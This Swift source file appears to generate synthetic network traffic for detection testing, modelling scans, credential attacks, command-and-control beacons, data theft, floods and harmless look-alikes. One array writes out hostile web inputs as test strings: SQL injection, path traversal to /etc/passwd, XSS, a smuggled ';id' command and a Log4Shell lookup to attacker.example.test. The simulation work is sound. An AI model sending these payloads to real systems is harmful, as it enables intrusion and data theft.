import Foundation
import PacketCraft

/// One pattern with its usual size. A plan can change every number.
struct IncidentKind: Sendable {
  let name: String
  let techniques: [String]
  let summary: String
  var count = 1
  /// Fewer connections would not show the pattern.
  var least = 1
  var every: UInt64 = 1000
  var jitter: UInt64 = 0
  var sources = 1
  var targets = 1
  var bytes = 0
  var sourceIsOutside = false
  var targetIsOutside = false
  /// False if the ports are the pattern.
  var portIsFree = true
  var protocols: [String] = []
  let build: @Sendable (inout IncidentStage, Int) throws -> Void

  var crossesBorder: Bool { sourceIsOutside || targetIsOutside }

  static let all = scans + passwords + channels + theft + floods + intrusions + harmless

  private static let second: UInt64 = 1_000_000

  // MARK: Discovery

  private static let open: Set<UInt16> = [22, 80, 443]
  /// A firewall drops what goes to these ports.
  private static func isFiltered(_ port: UInt16) -> Bool { port % 10 == 9 }

  private static func oddScan(_ name: String, _ flags: UInt8, _ summary: String) -> Self {
    Self(
      name: "scan.\(name)", techniques: ["T1046"], summary: summary, count: 200, least: 10, every: 5000,
      sourceIsOutside: true, portIsFree: false
    ) { stage, index in
      let port = stage.scanPort(index)
      let isSilent = open.contains(port) || isFiltered(port)
      stage.note("ports", port)
      stage.sum(isSilent ? "silent" : "refused")
      stage.add(
        index, port: port, ending: isSilent ? .unanswered : .refused, probe: .flags(flags, refused: !isSilent),
        fixedPort: true)
    }
  }

  private static let scans: [Self] = [
    Self(
      name: "scan.syn", techniques: ["T1046"], summary: "Half-open connections to many ports", count: 200, least: 10,
      every: 5000, sourceIsOutside: true, portIsFree: false
    ) { stage, index in
      let port = stage.scanPort(index)
      stage.note("ports", port)
      if open.contains(port) {
        stage.sum("open")
        stage.add(index, port: port, ending: .reset, probe: .halfOpen, fixedPort: true)
      } else if isFiltered(port) {
        stage.sum("silent")
        stage.add(index, port: port, ending: .unanswered, probe: .syn(answered: false), fixedPort: true)
      } else {
        stage.sum("refused")
        stage.add(index, port: port, ending: .refused, fixedPort: true)
      }
    },
    Self(
      name: "scan.connect", techniques: ["T1046"], summary: "Complete connections to many ports", count: 100, least: 10,
      every: 20_000, portIsFree: false
    ) { stage, index in
      let port = stage.scanPort(index)
      stage.note("ports", port)
      let ending: Conversation.Ending = open.contains(port) ? .reset : isFiltered(port) ? .unanswered : .refused
      stage.sum(open.contains(port) ? "open" : isFiltered(port) ? "silent" : "refused")
      stage.add(index, port: port, ending: ending, fixedPort: true)
    },
    oddScan("fin", 1, "Segments with only FIN to many ports"),
    oddScan("null", 0, "Segments without flags to many ports"),
    oddScan("xmas", 0x29, "Segments with FIN, PSH and URG to many ports"),
    Self(
      name: "scan.udp", techniques: ["T1046"], summary: "Datagrams to many ports", count: 100, least: 10,
      every: 50_000, sourceIsOutside: true, portIsFree: false
    ) { stage, index in
      let port = stage.scanPort(index)
      stage.note("ports", port)
      guard port == 53 else {
        stage.sum("silent")
        return stage.add(
          index, .udp, port: port, fixedPort: true, messages: [Message(fromServer: false, Content([0, 0, 0, 0]))])
      }
      stage.sum("open")
      try stage.add(index, "dns", case: "chaos")
    },
    Self(
      name: "sweep.hosts", techniques: ["T1018"], summary: "One port on many hosts", count: 200, least: 10,
      every: 10_000, targets: 200
    ) { stage, index in
      let isUp = index % 8 == 0
      stage.sum(isUp ? "open" : "silent")
      stage.add(
        index, port: 445, ending: isUp ? .reset : .unanswered, probe: isUp ? .halfOpen : .syn(answered: false))
    },
    Self(
      name: "accounts.kerberos", techniques: ["T1087.002"], summary: "Login names tried without a password",
      count: 100, least: 10, every: 30_000
    ) { stage, index in
      let exists = index % 10 == 0
      stage.note("users", index)
      stage.sum(exists ? "found" : "unknown")
      try stage.add(index, "kerberos") { KerberosModel.refuse("user\(index)", exists: exists, &$0) }
    },
    Self(
      name: "accounts.ldap", techniques: ["T1087.002", "T1069.002"],
      summary: "Searches for all accounts, groups and computers"
    ) { stage, index in
      stage.sum("searches", 6)
      try stage.add(index, "ldap") { LDAPModel.survey(entries: 200, &$0) }
    },
    Self(
      name: "shares.list", techniques: ["T1135"], summary: "The server service asked on many hosts", count: 20,
      least: 5, every: 200_000, targets: 20
    ) { stage, index in try stage.add(index, "smb", case: "pipe") },
    Self(
      name: "dns.zone-transfer", techniques: ["T1590.002"], summary: "A copy of a whole DNS zone", count: 2,
      every: second, targets: 2, sourceIsOutside: true
    ) { stage, index in
      stage.sum(index == 0 ? "transfers" : "refused")
      try stage.add(index, "dns-tcp", case: index == 0 ? "axfr" : "refused")
    },
    Self(
      name: "mail.addresses", techniques: ["T1589.002"], summary: "A mail server asked for valid addresses", count: 5,
      every: 5 * second, sourceIsOutside: true
    ) { stage, index in try stage.add(index, "smtp", case: "harvest") },
  ]

  // MARK: Credentials

  private static let refusals = [
    "ssh": "login.failed", "ftp": "login.failed", "smb": "login.failed", "ldap": "login.failed",
    "imap": "login.failed", "pop3": "login.failed", "smtp": "login.failed", "redis": "login.failed",
    "mysql": "refused.password", "postgres": "refused.password", "kerberos": "wrong-password",
  ]

  private static func askForPage(_ user: String, _ password: String, accepted: Bool, _ out: inout ConversationBuilder) {
    let secret = Data("\(user):\(password)".utf8).base64EncodedString()
    HTTPModel.visit(
      "GET", "/account", [("Authorization", "Basic \(secret)")], status: accepted ? 200 : 401,
      answer: Content(accepted ? "Welcome\n" : "Wrong name or password\n"), &out)
  }

  private static let passwords: [Self] = [
    Self(
      name: "password.guessing", techniques: ["T1110.001"], summary: "Many passwords for one account", count: 50,
      least: 5, every: 500_000, jitter: 20, sourceIsOutside: true, protocols: refusals.keys.sorted() + ["http"]
    ) { stage, index in
      let name = stage.settings.protocol ?? "ssh"
      stage.sum("failures")
      if let refusal = refusals[name] { return try stage.add(index, name, case: refusal) }
      try stage.add(index, name) { askForPage("admin", "guess\(index)", accepted: false, &$0) }
    },
    Self(
      name: "password.spraying", techniques: ["T1110.003"], summary: "One password for many accounts", count: 100,
      least: 10, every: 2 * second, jitter: 20, sourceIsOutside: true, protocols: ["http", "kerberos"]
    ) { stage, index in
      stage.note("users", index)
      stage.sum("failures")
      if stage.settings.protocol == "kerberos" {
        return try stage.add(index, "kerberos") { KerberosModel.refuse("user\(index)", exists: true, &$0) }
      }
      try stage.add(index, "http") { askForPage("user\(index)", "Winter2023", accepted: false, &$0) }
    },
    Self(
      name: "tickets.service", techniques: ["T1558.003"], summary: "Tickets with an old cipher for many services",
      count: 20, least: 5, every: 100_000
    ) { stage, index in
      stage.note("services", index)
      try stage.add(index, "kerberos") { KerberosModel.weakTicket(service: "sql\(index)", &$0) }
    },
    Self(
      name: "tickets.login", techniques: ["T1558.004"], summary: "Logins of many users who need no proof", count: 10,
      least: 3, every: 100_000
    ) { stage, index in
      stage.note("users", index)
      try stage.add(index, "kerberos") { KerberosModel.weakTicket(user: "user\(index)", &$0) }
    },
  ]

  // MARK: Command and control

  private static let channels: [Self] = [
    Self(
      name: "beacon.http", techniques: ["T1071.001"], summary: "Short requests at regular times", count: 60, least: 10,
      every: 60 * second, jitter: 10, targetIsOutside: true
    ) { stage, index in
      try stage.add(index, "http") { out in
        HTTPModel.visit(
          "GET", "/poll?id=7f3a90", [("User-Agent", "Mozilla/4.0 (compatible; MSIE 7.0)")], type: "text/plain",
          answer: Content("wait\n"), &out)
      }
    },
    Self(
      name: "beacon.tls", techniques: ["T1071.001", "T1573.002"],
      summary: "Short sessions at regular times with a certificate that signs itself", count: 60, least: 10,
      every: 60 * second, jitter: 10, targetIsOutside: true
    ) { stage, index in try stage.add(index, "tls", case: "tls12.self-signed", up: 200, down: 300, site: "relay.test")
    },
    Self(
      name: "beacon.dns", techniques: ["T1071.004"], summary: "Text records asked at regular times", count: 60,
      least: 10, every: 60 * second, jitter: 10
    ) { stage, index in
      try stage.add(index, "dns") { DNSModel.ask("c\(1000 + index).poll.test", type: 16, .texts(["wait"]), &$0) }
    },
    Self(
      name: "tunnel.dns", techniques: ["T1071.004", "T1572", "T1048.003"], summary: "Data inside the names of lookups",
      count: 300, least: 10, every: 50_000, jitter: 50
    ) { stage, index in
      var rng = stage.rng
      let name = (0..<3).map { _ in stage.letters(40...50, &rng, digits: true) }.joined(separator: ".") + ".t.test"
      let reply = stage.letters(100...200, &rng, digits: true)
      stage.rng = rng
      stage.note("names", name)
      try stage.add(index, "dns") { DNSModel.ask(name, type: 16, .texts([reply]), &$0) }
    },
    Self(
      name: "names.generated", techniques: ["T1568.002"], summary: "Lookups of random names, most of them missing",
      count: 100, least: 10, every: 300_000, jitter: 50
    ) { stage, index in
      var rng = stage.rng
      let name = stage.letters(12...20, &rng) + ".test"
      stage.rng = rng
      let exists = index % 25 == 24
      stage.note("names", name)
      stage.sum(exists ? "found" : "missing")
      try stage.add(index, "dns") { DNSModel.ask(name, exists ? .address([198, 19, 1, 9]) : .missing, &$0) }
    },
    Self(
      name: "port.unusual", techniques: ["T1571"], summary: "Known protocols on ports of others", count: 3, least: 1,
      every: 10 * second, targetIsOutside: true, portIsFree: false
    ) { stage, index in
      switch index % 3 {
      case 0: try stage.add(index, "ssh", case: "shell", port: 443)
      case 1: try stage.add(index, "http", case: "get", port: 4444)
      default: try stage.add(index, "ssh", case: "exec", port: 53)
      }
    },
    Self(
      name: "port.knocking", techniques: ["T1205.001"], summary: "Closed ports in a fixed order, then a connection",
      count: 4, least: 4, every: 300_000, sourceIsOutside: true, portIsFree: false
    ) { stage, index in
      if index % 4 == 3 { return try stage.add(index, "ssh", case: "shell") }
      stage.sum("knocks")
      stage.add(
        index, port: [7000, 8000, 9000][index % 4], ending: .unanswered, probe: .syn(answered: false), fixedPort: true)
    },
    Self(
      name: "download.program", techniques: ["T1105"], summary: "A Windows program over HTTP", bytes: 300_000,
      targetIsOutside: true
    ) { stage, index in
      let program = program(stage.bytes)
      try stage.add(index, "http") {
        HTTPModel.visit("GET", "/files/update.exe", type: "application/octet-stream", answer: program, &$0)
      }
    },
    Self(
      name: "mining", techniques: ["T1496.001"], summary: "The Stratum protocol of mining pools", targetIsOutside: true
    ) { stage, index in
      let lines: [(Bool, String, UInt64)] = [
        (false, #"{"id":1,"method":"mining.subscribe","params":["miner/1.0"]}"#, 0),
        (true, #"{"id":1,"result":[[["mining.notify","ae68"]],"08000002",4],"error":null}"#, 0),
        (false, #"{"id":2,"method":"mining.authorize","params":["wallet.worker1","x"]}"#, 0),
        (true, #"{"id":2,"result":true,"error":null}"#, 0),
      ]
      let work = (0..<20).flatMap { number -> [(Bool, String, UInt64)] in
        [
          (true, #"{"id":null,"method":"mining.notify","params":["job\#(number)","4d16b6f8",true]}"#, 20 * second),
          (
            false, #"{"id":\#(number + 4),"method":"mining.submit","params":["wallet.worker1","job\#(number)"]}"#,
            second
          ),
          (true, #"{"id":\#(number + 4),"result":true,"error":null}"#, 0),
        ]
      }
      stage.sum("results", 20)
      stage.add(
        index, port: 3333, ending: .abandoned,
        messages: (lines + work).map { Message(fromServer: $0.0, Content($0.1 + "\n"), pause: $0.2) })
    },
  ]

  /// The outer form of a program (PE), without any code.
  private static func program(_ size: Int) -> Content {
    var content = Content("MZ")
    content.append(fill: 0, count: 58)
    content.append([64, 0, 0, 0])
    content.append("PE\0\0")
    content.append(fill: 0, count: max(0, size - content.count))
    return content
  }

  // MARK: Theft of data

  private static let theft: [Self] = [
    Self(
      name: "upload.http", techniques: ["T1048.003"], summary: "A large upload in the clear", bytes: 20_000_000,
      targetIsOutside: true
    ) { stage, index in
      let size = stage.bytes / stage.count
      try stage.add(index, "http") {
        HTTPModel.visit("POST", "/upload", body: Content(fill: 0x7a, count: max(1, size)), answer: Content("ok\n"), &$0)
      }
    },
    Self(
      name: "upload.tls", techniques: ["T1048.002"], summary: "A large encrypted upload", bytes: 20_000_000,
      targetIsOutside: true
    ) { stage, index in
      let size = stage.bytes / stage.count
      guard size <= TLSSession.largestBody else {
        throw FlowError("upload.tls is limited to \(TLSSession.largestBody) bytes per connection")
      }
      try stage.add(index, "tls", case: "full.library", up: size, down: 200, site: "drop.test")
    },
    Self(
      name: "upload.ftp", techniques: ["T1048.003"], summary: "Two large files sent by FTP", bytes: 20_000_000,
      targetIsOutside: true
    ) { stage, index in
      // Each connection sends two files.
      try stage.add(index, "ftp", case: "upload", up: max(1, stage.bytes / stage.count / 2))
    },
    Self(
      name: "upload.slices", techniques: ["T1030", "T1048.003"], summary: "Uploads of equal size at regular times",
      count: 40, least: 10, every: 60 * second, bytes: 20_000_000, targetIsOutside: true
    ) { stage, index in
      let size = stage.bytes / stage.count
      try stage.add(index, "http") {
        HTTPModel.visit("POST", "/part", body: Content(fill: 0x7a, count: max(1, size)), answer: Content("ok\n"), &$0)
      }
    },
  ]

  // MARK: Denial of service

  private static let floods: [Self] = [
    Self(
      name: "flood.syn", techniques: ["T1499.001"], summary: "Connections that false addresses never complete",
      count: 5000, least: 100, every: 200, sources: 1000, sourceIsOutside: true
    ) { stage, index in
      // The queue of the server fills, and then it stays silent.
      let isAnswered = index < 256
      stage.sum(isAnswered ? "answered" : "silent")
      stage.add(
        index, port: 80, ending: isAnswered ? .abandoned : .unanswered, probe: .syn(answered: isAnswered))
    },
    Self(
      name: "flood.udp", techniques: ["T1498.001"], summary: "Large datagrams from many hosts", count: 5000, least: 100,
      every: 100, sources: 200, sourceIsOutside: true
    ) { stage, index in
      stage.add(index, .udp, port: 9000, messages: [Message(fromServer: false, Content(fill: 0x55, count: 1200))])
    },
    Self(
      name: "flood.http", techniques: ["T1499.002"], summary: "Costly requests from many hosts", count: 1000,
      least: 100, every: 2000, sources: 100, sourceIsOutside: true
    ) { stage, index in
      let word = stage.rng.next() % 1_000_000
      try stage.add(index, "http") {
        HTTPModel.visit("GET", "/search?q=\(word)", status: 503, answer: Content("Busy\n"), &$0)
      }
    },
    Self(
      name: "requests.slow", techniques: ["T1499.002"], summary: "Requests that never end", count: 100, least: 10,
      every: 20_000, sources: 4, sourceIsOutside: true
    ) { stage, index in
      var parts = [Message(fromServer: false, Content("GET / HTTP/1.1\r\nHost: www.example.test\r\n"))]
      for number in 0..<6 {
        parts.append(Message(fromServer: false, Content("X-Part-\(number): a\r\n"), pause: 10 * second))
      }
      stage.add(index, port: 80, ending: .abandoned, messages: parts)
    },
    Self(
      name: "amplification.dns", techniques: ["T1498.002"], summary: "Large DNS answers to a false source", count: 500,
      least: 50, every: 1000, targets: 50, sourceIsOutside: true
    ) { stage, index in
      let texts = (0..<12).map { "\($0) " + String(repeating: "x", count: 220) }
      try stage.add(index, "dns") { DNSModel.ask("large.test", type: 255, .texts(texts), &$0) }
    },
    Self(
      name: "amplification.ntp", techniques: ["T1498.002"], summary: "Lists of NTP clients sent to a false source",
      count: 200, least: 50, every: 1000, targets: 50, sourceIsOutside: true
    ) { stage, index in try stage.add(index, "ntp", case: "private.monitor") },
  ]

  // MARK: Attacks on services

  /// Well-known test strings that signature engines look for. None works against a real program.
  private static let hostile:
    [(method: String, target: String, header: (String, String)?, body: String?, status: Int)] = [
      ("GET", "/item?id=1%27%20OR%20%271%27=%271", nil, nil, 200),
      ("POST", "/search", nil, "q=1 UNION SELECT name FROM users", 500),
      ("GET", "/static/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd", nil, nil, 404),
      ("GET", "/page?name=%3Cscript%3Ealert(1)%3C/script%3E", nil, nil, 200),
      ("GET", "/cgi-bin/ping?host=127.0.0.1;id", nil, nil, 404),
      ("POST", "/upload", nil, "<?php echo 1; ?>", 403),
      ("GET", "/", ("X-Api-Version", "${jndi:ldap://attacker.example.test/a}"), nil, 200),
    ]

  private static let intrusions: [Self] = [
    Self(
      name: "web.attack", techniques: ["T1190"], summary: "Hostile input for web applications", count: 14, least: 7,
      every: 2 * second, jitter: 50, sourceIsOutside: true
    ) { stage, index in
      let item = hostile[index % hostile.count]
      stage.note("patterns", index % hostile.count)
      try stage.add(index, "http") {
        HTTPModel.visit(
          item.method, item.target, item.header.map { [$0] } ?? [], body: item.body.map { Content($0) },
          status: item.status, answer: Content("Done\n"), &$0)
      }
    },
    Self(
      name: "web.scan", techniques: ["T1595.002"], summary: "A scanner that names itself", count: 100, least: 10,
      every: 50_000, sourceIsOutside: true
    ) { stage, index in
      try stage.add(index, "http") {
        HTTPModel.visit(
          "GET", "/item?id=\(index)", [("User-Agent", "sqlmap/1.7 (https://sqlmap.org)")], answer: Content("Done\n"),
          &$0)
      }
    },
    Self(
      name: "web.wordlist", techniques: ["T1595.003"], summary: "Many paths, most of them missing", count: 200,
      least: 20, every: 20_000, sourceIsOutside: true
    ) { stage, index in
      let words = ["admin", "backup", "config", "login", "old", "private", "server-status", "test"]
      let path = "/\(words[index % words.count])\(index / words.count)"
      let exists = index % 40 == 3
      stage.note("paths", path)
      stage.sum(exists ? "found" : "missing")
      try stage.add(index, "http") {
        HTTPModel.visit(
          "GET", path, status: exists ? 200 : 404, answer: Content(exists ? "Page\n" : "Not found\n"), &$0)
      }
    },
    Self(
      name: "shares.program", techniques: ["T1021.002"],
      summary: "A program copied to the administrative shares of several hosts", count: 5, every: 5 * second,
      targets: 5,
      bytes: 60_000
    ) { stage, index in
      let program = program(min(60_000, max(68, stage.bytes / stage.count)))
      try stage.add(index, "smb") { try SMBModel.deploy(program, &$0) }
    },
  ]

  // MARK: Harmless traffic that looks alike

  private static let harmless: [Self] = [
    Self(
      name: "harmless.backup", techniques: [], summary: "A large upload to a backup server", bytes: 20_000_000
    ) { stage, index in
      let size = stage.bytes / stage.count
      try stage.add(index, "http") {
        HTTPModel.visit(
          "PUT", "/backup/daily.tar", body: Content(fill: 0x62, count: max(1, size)), answer: Content("ok\n"), &$0)
      }
    },
    Self(
      name: "harmless.monitoring", techniques: [], summary: "One host checks many servers in turn", count: 200,
      least: 10, every: 200_000, targets: 50
    ) { stage, index in
      try stage.add(index, "http") {
        HTTPModel.visit(
          "GET", "/health", [("User-Agent", "monitor/2.0")], type: "text/plain", answer: Content("up\n"), &$0)
      }
    },
    Self(
      name: "harmless.update-check", techniques: [], summary: "A program asks for updates at regular times", count: 60,
      least: 10, every: 60 * second, jitter: 10, targetIsOutside: true
    ) { stage, index in
      try stage.add(index, "http") {
        HTTPModel.visit(
          "GET", "/version.json", [("User-Agent", "Updater/5.1")], type: "application/json",
          answer: Content("{\"latest\":\"5.1\"}\n"), &$0)
      }
    },
    Self(
      name: "harmless.block-list", techniques: [], summary: "A mail server looks senders up in a block list",
      count: 100,
      least: 10, every: 300_000, jitter: 50
    ) { stage, index in
      let bytes = stage.rng.next()
      let name = (0..<4).map { String(bytes >> (8 * UInt64($0)) & 255) }.joined(separator: ".") + ".list.example.test"
      let isListed = index % 10 == 9
      stage.note("names", name)
      stage.sum(isListed ? "found" : "missing")
      try stage.add(index, "dns") { DNSModel.ask(name, isListed ? .address([127, 0, 0, 2]) : .missing, &$0) }
    },
    Self(
      name: "harmless.long-names", techniques: [], summary: "Long names of storage servers", count: 100, least: 10,
      every: 300_000, jitter: 50
    ) { stage, index in
      var rng = stage.rng
      let name =
        "p\(index % 5)-" + stage.letters(30...45, &rng, digits: true) + ".storage.eu-central.cloud.example.test"
      stage.rng = rng
      stage.note("names", name)
      try stage.add(index, "dns") { DNSModel.ask(name, .address([198, 19, 1, 8]), &$0) }
    },
    Self(
      name: "harmless.wrong-password", techniques: [], summary: "Two typing errors, then a login", count: 3, least: 3,
      every: 6 * second, jitter: 50
    ) { stage, index in
      let isLast = index == stage.count - 1
      stage.sum(isLast ? "logins" : "failures")
      try stage.add(index, "http") { askForPage("alice", isLast ? "right" : "wrong\(index)", accepted: isLast, &$0) }
    },
    Self(
      name: "harmless.crawler", techniques: [], summary: "A search engine reads many pages", count: 200, least: 20,
      every: 500_000, jitter: 50, sourceIsOutside: true
    ) { stage, index in
      let isMissing = index % 20 == 19
      stage.note("paths", index)
      stage.sum(isMissing ? "missing" : "found")
      try stage.add(index, "http") {
        HTTPModel.visit(
          "GET", index == 0 ? "/robots.txt" : "/articles/\(index)", [("User-Agent", "ExampleBot/1.0 (search)")],
          status: isMissing ? 404 : 200, answer: Content(fill: 0x61, count: 3000), &$0)
      }
    },
    Self(
      name: "harmless.self-signed", techniques: [], summary: "The settings page of a printer"
    ) { stage, index in
      try stage.add(index, "tls", case: "tls12.self-signed", up: 400, down: 8000, site: "printer.example.test")
    },
  ]
}
